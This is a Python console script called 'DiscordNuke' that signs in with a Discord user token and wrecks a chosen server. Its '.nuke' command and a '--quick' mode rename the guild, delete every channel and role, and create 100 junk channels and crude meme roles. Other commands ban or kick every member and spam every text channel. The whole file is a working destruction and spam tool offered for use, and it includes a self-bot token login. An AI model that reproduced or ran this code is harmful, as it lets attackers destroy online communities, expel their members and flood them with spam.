#!/usr/bin/env python3
"""
DiscordNuke — console edition.
Launcher animation + REPL + full .nuke command.
"""
from __future__ import annotations

import base64
import json
import os
import random
import sys
import threading
import time
from pathlib import Path
from typing import Any

import requests

BASE = "https://discord.com/api/v10"
UA = "DiscordNuke-Console/1.0"

# ─────────────────────────────────────────────────────────── ANSI helpers ──
R = "\033[0m"
B = "\033[1m"
DIM = "\033[2m"
RED = "\033[91m"
GRN = "\033[92m"
YEL = "\033[93m"
CYN = "\033[96m"
MAG = "\033[95m"
WHT = "\033[97m"
CLR = "\033[2J\033[H"


def clear() -> None:
    sys.stdout.write(CLR)
    sys.stdout.flush()


def type_out(text: str, delay: float = 0.004, end: str = "\n") -> None:
    for ch in text:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(delay)
    sys.stdout.write(end)
    sys.stdout.flush()


def spinner(text: str, duration: float = 1.0) -> None:
    frames = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
    end = time.time() + duration
    i = 0
    while time.time() < end:
        sys.stdout.write(f"\r  {CYN}{frames[i % len(frames)]}{R}  {DIM}{text}{R}")
        sys.stdout.flush()
        time.sleep(0.08)
        i += 1
    sys.stdout.write(f"\r  {GRN}✔{R}  {text}{R}\n")
    sys.stdout.flush()


def progress_bar(label: str, current: int, total: int, width: int = 30) -> None:
    frac = current / max(1, total)
    filled = int(frac * width)
    bar = f"{GRN}{'█' * filled}{DIM}{'░' * (width - filled)}{R}"
    sys.stdout.write(f"\r  {label:<22} {bar} {current}/{total}")
    sys.stdout.flush()


def ok(msg: str) -> None:
    print(f"  {GRN}✔{R}  {msg}")


def err(msg: str) -> None:
    print(f"  {RED}✖{R}  {msg}")


def info(msg: str) -> None:
    print(f"  {CYN}·{R}  {msg}")


# ─────────────────────────────────────────────────────────── animation ──
BANNER = r"""
   ██████╗ ██╗   ██╗███╗   ██╗██╗  ██╗
   ██╔══██╗██║   ██║████╗  ██║██║ ██╔╝
   ██║  ██║██║   ██║██╔██╗ ██║█████╔╝
   ██║  ██║██║   ██║██║╚██╗██║██╔═██╗
   ██████╔╝╚██████╔╝██║ ╚████║██║  ██╗
   ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝╚═╝  ╚═╝
        {PLUMA}·  console edition  ·{R}
"""


EXPLOSION = r"""
   {Y}        .  *  .     .   *    .   .     {R}
   {Y}   *  .      {RED}☢{R}{Y}    .   .   {RED}☢{R}{Y}     *  .{R}
   {Y} .     .  {RED}☢   ☢   ☢   ☢   ☢{R}{Y}     . {R}
   {Y}   {RED}INITIATING FULL DESTRUCTION{R}{Y}   .   {R}
   {Y} .     .  {RED}☢   ☢   ☢   ☢   ☢{R}{Y}     . {R}
   {Y}   *  .      {RED}☢{R}{Y}    .   .   {RED}☢{R}{Y}     *  .{R}
   {Y}        '  *  '     '   *    '   '     {R}
"""


def banner() -> None:
    clear()
    print()
    print(BANNER.format(PLUMA=f"{MAG}{B}       P L U M A{R}"))


def intro() -> None:
    banner()
    time.sleep(0.3)
    spinner("warming up the bench", 0.9)
    spinner("loading discord endpoints", 0.8)
    spinner("arming commands", 0.6)
    time.sleep(0.2)
    print()
    type_out(f"  {DIM}type {WHT}.help{R}{DIM} for commands, {WHT}.quit{R}{DIM} to exit.{R}", 0.002)
    print()


def explosion() -> None:
    print()
    for _ in range(3):
        clear()
        print(EXPLOSION.format(RED=RED, Y=YEL, R=R))
        time.sleep(0.15)
        clear()
        print(EXPLOSION.format(RED=RED + B, Y=RED, R=R))
        time.sleep(0.15)
    clear()
    print(EXPLOSION.format(RED=RED + B, Y=YEL, R=R))
    time.sleep(0.6)


# ─────────────────────────────────────────────────────────── rate limiter ──
class RateLimiter:
    def __init__(self, max_per_second: int = 45) -> None:
        self._lock = threading.Lock()
        self._max = max_per_second
        self._global: list[float] = []
        self._buckets: dict[str, float] = {}

    def acquire(self, route: str) -> None:
        with self._lock:
            now = time.time()
            self._global = [t for t in self._global if now - t < 1.0]
            if len(self._global) >= self._max:
                wait = 1.0 - (now - self._global[0])
                if wait > 0:
                    time.sleep(wait)
            self._global.append(time.time())
            nxt = self._buckets.get(route, 0.0)
            if nxt > time.time():
                time.sleep(nxt - time.time())

    def defer(self, route: str, retry_after: float) -> None:
        with self._lock:
            self._buckets[route] = time.time() + retry_after + 0.1

    def note(self, route: str, headers: dict[str, str]) -> None:
        try:
            remaining = int(headers.get("X-RateLimit-Remaining", "999"))
            reset = float(headers.get("X-RateLimit-Reset-After", "0"))
        except (TypeError, ValueError):
            return
        if remaining <= 1 and reset > 0:
            self.defer(route, reset)


# ─────────────────────────────────────────────────────────── client ──
class Client:
    def __init__(self, token: str) -> None:
        self.token = token
        self.session = requests.Session()
        self.session.headers.update({
            "Authorization": token,
            "User-Agent": UA,
            "Content-Type": "application/json",
        })
        self.limiter = RateLimiter()

    def _req(self, method: str, path: str,
             body: Any = None, _retry: bool = False) -> Any:
        route = f"{method} {path.split('?')[0]}"
        self.limiter.acquire(route)
        try:
            r = self.session.request(method, BASE + path,
                                     json=body, timeout=20)
        except requests.RequestException as e:
            if not _retry:
                time.sleep(1.0)
                return self._req(method, path, body, True)
            raise RuntimeError(f"network: {e}") from e

        if r.status_code == 429:
            try:
                retry_after = float(r.json().get("retry_after", 1.0))
            except (ValueError, json.JSONDecodeError):
                retry_after = 1.0
            self.limiter.defer(route, retry_after)
            if not _retry:
                return self._req(method, path, body, True)
            raise RuntimeError(f"429 (retry_after={retry_after})")

        self.limiter.note(route, dict(r.headers))

        if 200 <= r.status_code < 300:
            if not r.content:
                return None
            try:
                return r.json()
            except json.JSONDecodeError:
                return None

        msg = f"HTTP {r.status_code}"
        try:
            p = r.json()
            if isinstance(p, dict) and "message" in p:
                msg = p["message"]
        except (ValueError, json.JSONDecodeError):
            pass
        raise RuntimeError(msg)

    # --- read ---
    def me(self) -> dict:
        return self._req("GET", "/users/@me")

    def guilds(self) -> list[dict]:
        return self._req("GET", "/users/@me/guilds") or []

    def channels(self, gid: str) -> list[dict]:
        return self._req("GET", f"/guilds/{gid}/channels") or []

    def roles(self, gid: str) -> list[dict]:
        return self._req("GET", f"/guilds/{gid}/roles") or []

    def members(self, gid: str) -> list[dict]:
        out, after = [], None
        while True:
            path = f"/guilds/{gid}/members?limit=1000"
            if after:
                path += f"&after={after}"
            page = self._req("GET", path) or []
            if not page:
                break
            out.extend(page)
            after = page[-1]["user"]["id"]
        return out

    # --- mutations ---
    def patch_me_name(self, name: str) -> None:
        self._req("PATCH", "/users/@me", {"username": name})

    def patch_me_avatar(self, path: str) -> None:
        raw = Path(path).read_bytes()
        b64 = base64.b64encode(raw).decode("ascii")
        ext = Path(path).suffix.lower()
        mime = {".png": "image/png", ".jpg": "image/jpeg",
                ".jpeg": "image/jpeg", ".gif": "image/gif"}.get(ext, "image/png")
        self._req("PATCH", "/users/@me", {
            "avatar": f"data:{mime};base64,{b64}"
        })

    def patch_guild(self, gid: str, name: str) -> None:
        self._req("PATCH", f"/guilds/{gid}", {"name": name})

    def create_channel(self, gid: str, name: str) -> dict:
        return self._req("POST", f"/guilds/{gid}/channels",
                         {"name": name, "type": 0})

    def create_role(self, gid: str, name: str, color: int) -> dict:
        return self._req("POST", f"/guilds/{gid}/roles",
                         {"name": name, "color": color, "permissions": "0"})

    def delete_channel(self, cid: str) -> None:
        self._req("DELETE", f"/channels/{cid}")

    def delete_role(self, gid: str, rid: str) -> None:
        self._req("DELETE", f"/guilds/{gid}/roles/{rid}")

    def kick(self, gid: str, uid: str) -> None:
        self._req("DELETE", f"/guilds/{gid}/members/{uid}")

    def ban(self, gid: str, uid: str) -> None:
        self._req("PUT", f"/guilds/{gid}/bans/{uid}",
                  {"delete_message_days": 7})

    def send(self, cid: str, text: str) -> None:
        self._req("POST", f"/channels/{cid}/messages", {"content": text})


# ─────────────────────────────────────────────────────────── meme roles ──
MEME_ROLES: list[tuple[str, int]] = [
    ("🍆 daddy",            0xE91E63),
    ("certified goblin",    0x4CAF50),
    ("sigma male",          0x9C27B0),
    ("copium dealer",       0x00BCD4),
    ("based department",    0xFF5722),
    ("touched grass",       0x8BC34A),
    ("still loading",       0x607D8B),
    ("NPC",                 0x795548),
    ("🤡 clown",            0xF44336),
    ("crying in the club",  0x3F51B5),
    ("auto-clicker",        0xFFEB3B),
    ("stonks",              0x4CAF50),
    ("didn't ask",          0x9E9E9E),
    ("L + ratio",           0x212121),
    ("no bitches?",         0x673AB7),
    ("e-girl",              0xFF4081),
    ("e-boy",               0x2196F3),
    ("keyboard warrior",    0xFFC107),
    ("lurker",              0x455A64),
    ("lurker king",         0xFF6F00),
]

CHANNEL_NAMES = [
    "general", "memes", "nudes", "cope", "brainrot", "goblins",
    "nuked", "lobby", "chat", "spam", "dead-chat", "vibe",
    "sigma", "chad", "ratio", "based", "cringe", "cursed",
    "funny", "gaming", "music", "art", "shitpost",
]


# ─────────────────────────────────────────────────────────── state ──
class State:
    client: Client | None = None
    guilds: list[dict] = []
    target_gid: str | None = None
    target_name: str | None = None


# ─────────────────────────────────────────────────────────── commands ──
def cmd_token(args: list[str]) -> None:
    if not args:
        err("usage: .token <your_token>")
        return
    state = State
    state.client = Client(args[0])
    spinner("validating token", 0.8)
    try:
        me = state.client.me()
        ok(f"logged in as {me.get('username')}#{me.get('discriminator', '0')}")
    except Exception as e:
        err(f"login failed: {e}")
        state.client = None


def cmd_me(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    try:
        me = State.client.me()
        print()
        info(f"id:       {me.get('id')}")
        info(f"username: {me.get('username')}")
        info(f"email:    {me.get('email', '(hidden)')}")
        info(f"avatar:   {me.get('avatar') or '(none)'}")
    except Exception as e:
        err(str(e))


def cmd_guilds(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    try:
        State.guilds = State.client.guilds()
        print()
        for i, g in enumerate(State.guilds, 1):
            mark = CYN + "→" + R if g["id"] == State.target_gid else " "
            print(f"  {mark} {WHT}{i:>2}{R}  {g['name']:<32} {DIM}{g['id']}{R}")
    except Exception as e:
        err(str(e))


def cmd_target(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not args:
        return err("usage: .target <#|id>")
    if not State.guilds:
        State.guilds = State.client.guilds()
    sel = args[0]
    if sel.isdigit() and len(sel) < 5:
        idx = int(sel) - 1
        if 0 <= idx < len(State.guilds):
            State.target_gid = State.guilds[idx]["id"]
            State.target_name = State.guilds[idx]["name"]
            return ok(f"target: {State.target_name} ({State.target_gid})")
        return err("index out of range")
    match = next((g for g in State.guilds if g["id"] == sel), None)
    if match:
        State.target_gid = match["id"]
        State.target_name = match["name"]
        ok(f"target: {match['name']} ({match['id']})")
    else:
        err("guild not found")


def cmd_name(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    new = " ".join(args).strip()
    if not new:
        return err("usage: .name <new_name>")
    try:
        State.client.patch_me_name(new)
        ok(f"username → {new}")
    except Exception as e:
        err(str(e))


def cmd_avatar(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not args:
        return err("usage: .avatar <path_to_image>")
    if not Path(args[0]).exists():
        return err(f"file not found: {args[0]}")
    try:
        spinner("uploading avatar", 0.6)
        State.client.patch_me_avatar(args[0])
        ok("avatar updated")
    except Exception as e:
        err(str(e))


def cmd_gname(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    new = " ".join(args).strip()
    if not new:
        return err("usage: .gname <new_name>")
    try:
        State.client.patch_guild(State.target_gid, new)
        ok(f"guild name → {new}")
    except Exception as e:
        err(str(e))


def cmd_channels(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    n = int(args[0]) if args and args[0].isdigit() else 10
    for i in range(1, n + 1):
        name = f"{random.choice(CHANNEL_NAMES)}-{i:03d}"
        try:
            State.client.create_channel(State.target_gid, name)
        except Exception:
            pass
        progress_bar("creating channels", i, n)
    print()
    ok(f"{n} channels created")


def cmd_roles(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    for i, (name, color) in enumerate(MEME_ROLES, 1):
        try:
            State.client.create_role(State.target_gid, name, color)
        except Exception:
            pass
        progress_bar("creating roles", i, len(MEME_ROLES))
    print()
    ok(f"{len(MEME_ROLES)} meme roles created")


def cmd_banall(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    if input(f"  {YEL}ban everyone in '{State.target_name}'? type YES: {R}").strip() != "YES":
        return
    try:
        members = State.client.members(State.target_gid)
    except Exception as e:
        return err(str(e))
    for i, m in enumerate(members, 1):
        uid = m["user"]["id"]
        try:
            State.client.ban(State.target_gid, uid)
        except Exception:
            pass
        progress_bar("banning members", i, len(members))
    print()
    ok(f"banned {len(members)}")


def cmd_kickall(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    if input(f"  {YEL}kick everyone from '{State.target_name}'? type YES: {R}").strip() != "YES":
        return
    try:
        members = State.client.members(State.target_gid)
    except Exception as e:
        return err(str(e))
    for i, m in enumerate(members, 1):
        uid = m["user"]["id"]
        try:
            State.client.kick(State.target_gid, uid)
        except Exception:
            pass
        progress_bar("kicking members", i, len(members))
    print()
    ok(f"kicked {len(members)}")


def cmd_spam(args: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set (.target)")
    n = int(args[0]) if args and args[0].isdigit() else 20
    chans = [c for c in State.client.channels(State.target_gid)
             if c.get("type") == 0]
    if not chans:
        return err("no text channels")
    total = len(chans) * n
    done = 0
    for ch in chans:
        for i in range(n):
            try:
                State.client.send(ch["id"], f"nuked {i + 1}")
            except Exception:
                pass
            done += 1
            progress_bar("spamming", done, total)
    print()
    ok(f"{done} messages")


def cmd_nuke(_: list[str]) -> None:
    if not State.client:
        return err("login first (.token)")
    if not State.target_gid:
        return err("no target set — .target <#>")

    print()
    info(f"target: {WHT}{State.target_name}{R} ({State.target_gid})")
    if input(f"  {RED}{B}FULL NUKE?{R} type {WHT}YES{R}: ").strip() != "YES":
        return info("cancelled")

    new_name = input(f"  new {WHT}username{R} (Enter skip): ").strip()
    avatar_path = input(f"  {WHT}avatar{R} path (Enter skip): ").strip()
    new_gname = input(f"  new {WHT}guild name{R} (Enter = nuked-by-pluma): ").strip() \
        or "nuked-by-pluma"

    explosion()

    # 1. personal values
    if new_name:
        try:
            State.client.patch_me_name(new_name)
            ok(f"username → {new_name}")
        except Exception as e:
            err(f"username: {e}")
    if avatar_path and Path(avatar_path).exists():
        try:
            State.client.patch_me_avatar(avatar_path)
            ok("avatar updated")
        except Exception as e:
            err(f"avatar: {e}")

    # 2. rename guild
    try:
        State.client.patch_guild(State.target_gid, new_gname)
        ok(f"guild → {new_gname}")
    except Exception as e:
        err(f"guild rename: {e}")

    # 3. delete channels
    try:
        chans = [c for c in State.client.channels(State.target_gid)
                 if c["id"] != State.target_gid]
    except Exception:
        chans = []
    for i, c in enumerate(chans, 1):
        try:
            State.client.delete_channel(c["id"])
        except Exception:
            pass
        progress_bar("deleting channels", i, len(chans))
    print()
    ok(f"deleted {len(chans)} channels")

    # 4. delete roles
    try:
        roles = [r for r in State.client.roles(State.target_gid)
                 if r["name"] != "@everyone"]
    except Exception:
        roles = []
    for i, r in enumerate(roles, 1):
        try:
            State.client.delete_role(State.target_gid, r["id"])
        except Exception:
            pass
        progress_bar("deleting roles", i, len(roles))
    print()
    ok(f"deleted {len(roles)} roles")

    # 5. create 100 channels
    for i in range(1, 101):
        name = f"{random.choice(CHANNEL_NAMES)}-{i:03d}"
        try:
            State.client.create_channel(State.target_gid, name)
        except Exception:
            pass
        progress_bar("creating channels", i, 100)
    print()
    ok("100 channels created")

    # 6. meme roles
    for i, (name, color) in enumerate(MEME_ROLES, 1):
        try:
            State.client.create_role(State.target_gid, name, color)
        except Exception:
            pass
        progress_bar("creating meme roles", i, len(MEME_ROLES))
    print()
    ok(f"{len(MEME_ROLES)} meme roles created")

    print()
    print(f"  {MAG}{B}  ██  NUKE COMPLETE  ██{R}")
    print()


def cmd_help(_: list[str]) -> None:
    print()
    rows = [
        (".token <tok>",       "login with user token"),
        (".me",                "whoami"),
        (".guilds",            "list guilds"),
        (".target <#>|id",     "pick target guild"),
        (".nuke",              "FULL NUKE: rename + avatar + 100 channels + roles"),
        (".name <new>",        "change your username"),
        (".avatar <path>",     "change your avatar"),
        (".gname <new>",       "rename target guild"),
        (".channels <n>",      "create n channels on target"),
        (".roles",             "create meme roles on target"),
        (".banall",            "ban all members"),
        (".kickall",           "kick all members"),
        (".spam <n>",          "n messages per text channel"),
        (".help",              "this list"),
        (".quit",              "exit"),
    ]
    for cmd, desc in rows:
        print(f"  {CYN}{cmd:<22}{R} {desc}")
    print()


def cmd_quit(_: list[str]) -> None:
    print()
    type_out(f"  {DIM}bench light off. see you next time.{R}", 0.01)
    print()
    sys.exit(0)


# ─────────────────────────────────────────────────────────── REPL ──
COMMANDS = {
    ".token": cmd_token,
    ".me": cmd_me,
    ".guilds": cmd_guilds,
    ".target": cmd_target,
    ".name": cmd_name,
    ".avatar": cmd_avatar,
    ".gname": cmd_gname,
    ".channels": cmd_channels,
    ".roles": cmd_roles,
    ".banall": cmd_banall,
    ".kickall": cmd_kickall,
    ".spam": cmd_spam,
    ".nuke": cmd_nuke,
    ".help": cmd_help,
    ".quit": cmd_quit,
    ".exit": cmd_quit,
}


def repl() -> None:
    while True:
        target = f"{DIM}[{State.target_name or '—'}]{R}" if State.target_gid else ""
        prompt = f"\n  {MAG}dsnuke{R} {target} {WHT}>{R} "
        try:
            line = input(prompt).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            cmd_quit([])
        if not line:
            continue
        if not line.startswith("."):
            line = "." + line
        parts = line.split()
        cmd, args = parts[0].lower(), parts[1:]
        fn = COMMANDS.get(cmd)
        if not fn:
            err(f"unknown: {cmd} — try .help")
            continue
        try:
            fn(args)
        except Exception as e:
            err(str(e))


def quick_mode(args: list[str]) -> None:
    if len(args) < 1:
        err("usage: dsnuke.py --quick <token> [avatar] [username] [gname]")
        sys.exit(1)
    token    = args[0]
    avatar   = args[1] if len(args) > 1 else ""
    username = args[2] if len(args) > 2 else ""
    gname    = args[3] if len(args) > 3 else "nuked-by-pluma"

    banner()
    spinner("validating token", 0.8)
    State.client = Client(token)
    try:
        me = State.client.me()
        ok(f"logged in as {me.get('username')}#{me.get('discriminator', '0')}")
    except Exception as e:
        err(f"login failed: {e}")
        sys.exit(1)

    State.guilds = State.client.guilds()
    print()
    info(f"{len(State.guilds)} guilds:")
    print()
    for i, g in enumerate(State.guilds, 1):
        print(f"  {WHT}{i:>2}{R}  {g['name']:<32} {DIM}{g['id']}{R}")
    print()
    try:
        sel = int(input(f"  select target #{WHT}1-{len(State.guilds)}{R}: "))
    except (ValueError, KeyboardInterrupt):
        err("no selection"); sys.exit(1)
    if not (1 <= sel <= len(State.guilds)):
        err("out of range"); sys.exit(1)
    State.target_gid  = State.guilds[sel-1]["id"]
    State.target_name = State.guilds[sel-1]["name"]
    ok(f"target: {State.target_name}")

    print()
    info(f"username   → {WHT}{username or '(skip)'}{R}")
    info(f"avatar     → {WHT}{avatar or '(skip)'}{R}")
    info(f"guild name → {WHT}{gname}{R}")
    print()
    if input(f"  {RED}{B}FIRE?{R} type {WHT}YES{R}: ").strip() != "YES":
        info("cancelled"); sys.exit(0)

    explosion()

    if username:
        try:
            State.client.patch_me_name(username)
            ok(f"username → {username}")
        except Exception as e:
            err(f"username: {e}")

    if avatar and Path(avatar).exists():
        try:
            State.client.patch_me_avatar(avatar)
            ok("avatar updated")
        except Exception as e:
            err(f"avatar: {e}")

    try:
        State.client.patch_guild(State.target_gid, gname)
        ok(f"guild → {gname}")
    except Exception as e:
        err(f"guild rename: {e}")

    try:
        chans = [c for c in State.client.channels(State.target_gid)
                 if c["id"] != State.target_gid]
    except Exception:
        chans = []
    for i, c in enumerate(chans, 1):
        try:
            State.client.delete_channel(c["id"])
        except Exception:
            pass
        progress_bar("deleting channels", i, len(chans))
    print()
    ok(f"deleted {len(chans)} channels")

    try:
        roles = [r for r in State.client.roles(State.target_gid)
                 if r["name"] != "@everyone"]
    except Exception:
        roles = []
    for i, r in enumerate(roles, 1):
        try:
            State.client.delete_role(State.target_gid, r["id"])
        except Exception:
            pass
        progress_bar("deleting roles", i, len(roles))
    print()
    ok(f"deleted {len(roles)} roles")

    for i in range(1, 101):
        name = f"{random.choice(CHANNEL_NAMES)}-{i:03d}"
        try:
            State.client.create_channel(State.target_gid, name)
        except Exception:
            pass
        progress_bar("creating channels", i, 100)
    print()
    ok("100 channels created")

    for i, (name, color) in enumerate(MEME_ROLES, 1):
        try:
            State.client.create_role(State.target_gid, name, color)
        except Exception:
            pass
        progress_bar("creating meme roles", i, len(MEME_ROLES))
    print()
    ok(f"{len(MEME_ROLES)} meme roles created")

    print()
    print(f"  {MAG}{B}  ██  NUKE COMPLETE  ██{R}")
    print()


def main() -> None:
    intro()
    repl()


if __name__ == "__main__":
    try:
        if "--quick" in sys.argv:
            idx = sys.argv.index("--quick")
            quick_mode(sys.argv[idx + 1:])
        else:
            main()
    except KeyboardInterrupt:
        print("\n  bye\n")
